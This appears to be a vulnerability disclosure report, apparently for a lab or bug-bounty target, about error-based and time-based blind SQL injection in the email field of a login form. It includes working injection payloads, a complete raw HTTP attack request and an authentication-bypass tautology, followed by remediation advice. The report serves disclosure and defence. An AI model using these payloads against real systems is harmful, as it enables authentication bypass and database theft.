## Title
DevCommunity (ButterCMS) - Error-Based and Time-Based Blind SQL Injection in Discussion Login (`email` POST Parameter)

## Description
**Affected URL:** https://reviews.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the `email` POST parameter of the **Login to Discussion** authentication endpoint on `reviews.pwnedbox.site`. When a user submits login credentials (`action=login`), the application concatenates the `email` parameter directly into a MariaDB `SELECT` query inside `/opt/lampp/htdocs/subdomains/reviews/index.php` (line `171`) without parameterization or input sanitization. Appending a single quote (`admin@test.com'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a time-based blind SQL injection payload (`admin@test.com'XOR(if(now()=sysdate(),sleep(10),0))OR'`) confirms arbitrary SQL execution by delaying the server response by `10,580` milliseconds (`~10.5` seconds).

## Steps to Reproduce
1. Navigate to `https://reviews.pwnedbox.site/`, click **Login** under the **Leave a Reply** section to open the **Login to Discussion** modal, enter `admin@test.com'` in the **Email Address** field along with any password, and click **Login**.
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://reviews.pwnedbox.site/index.php`, exposing `/opt/lampp/htdocs/subdomains/reviews/index.php` on line `171`.
3. Capture the `POST /index.php` request in Burp Suite Repeater and replace the `email` parameter value with a URL-encoded time-based blind SQL injection payload: `action=login&email=admin%40test.com%27XOR%28if%28now%28%29%3dsysdate%28%29%2Csleep%2810%29%2C0%29%29OR%27&password=drjtykl`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,580 millis` (`cfOrigin;dur=10356` ms) to return, confirming arbitrary SQL execution on the database server.

## POC (Proof of Concept)
**Target Endpoint:** `https://reviews.pwnedbox.site/index.php`

**Error-Based Trigger Input (`email` parameter):**
```text
admin@test.com'
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'admin@test.com''' at line 1 in /opt/lampp/htdocs/subdomains/reviews/index.php:171 Stack trace: #0 /opt/lampp/htdocs/subdomains/reviews/index.php(171): mysqli_query(Object(mysqli), 'SELECT * FROM r...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/reviews/index.php on line 171
```

**Time-Based Blind SQLi HTTP Request:**
```http
POST /index.php HTTP/2
Host: reviews.pwnedbox.site
Cookie: PHPSESSID=2d373d9cd7405dcc81b62225cc4a0292
Content-Type: application/x-www-form-urlencoded
Content-Length: 122

action=login&email=admin%40test.com%27XOR%28if%28now%28%29%3dsysdate%28%29%2Csleep%2810%29%2C0%29%29OR%27&password=drjtykl
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=7,cfOrigin;dur=10356
```
*(Total response time: `10,580` milliseconds)*

**Visual Evidence:**
- **Login to Discussion** modal on `reviews.pwnedbox.site` submitting `admin@test.com'` in the **Email Address** field.
  <img width="1792" height="842" alt="image" src="https://github.com/user-attachments/assets/412cae2c-4181-4f59-989a-cb3d81bedf33" /><br><br>

- Browser response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/reviews/index.php:171`.
  <img width="1842" height="205" alt="image" src="https://github.com/user-attachments/assets/a976c2fb-238b-403a-87a9-0b1c2450ef8c" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `sleep(10)` injected into `email` and recording a `10,580 millis` (`10.6s`) server delay.
  <img width="1915" height="986" alt="image" src="https://github.com/user-attachments/assets/90b48451-44b3-47e5-9b77-416480f957aa" /><br>

## Impact
Because untrusted user input in the `email` parameter is interpolated directly into backend SQL queries:
- **Authentication Bypass & Account Takeover:** Attackers can bypass discussion login authentication (e.g., via tautology payloads such as `' OR 1=1 -- -`) to impersonate registered users or administrators without valid credentials.
- **Unauthorized Database Exfiltration:** Attackers can enumerate and extract sensitive data from the MariaDB database—including user email addresses, password hashes, session tokens, and backend application tables—using error-based or blind SQL injection techniques.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/reviews/index.php` (line `171`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "s", $email)`) rather than concatenating `$_POST['email']` directly into the SQL query string. 2. **Validate Email Input Format:** Validate `email` using `filter_var($email, FILTER_VALIDATE_EMAIL)` prior to executing database queries.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never exposed to users.
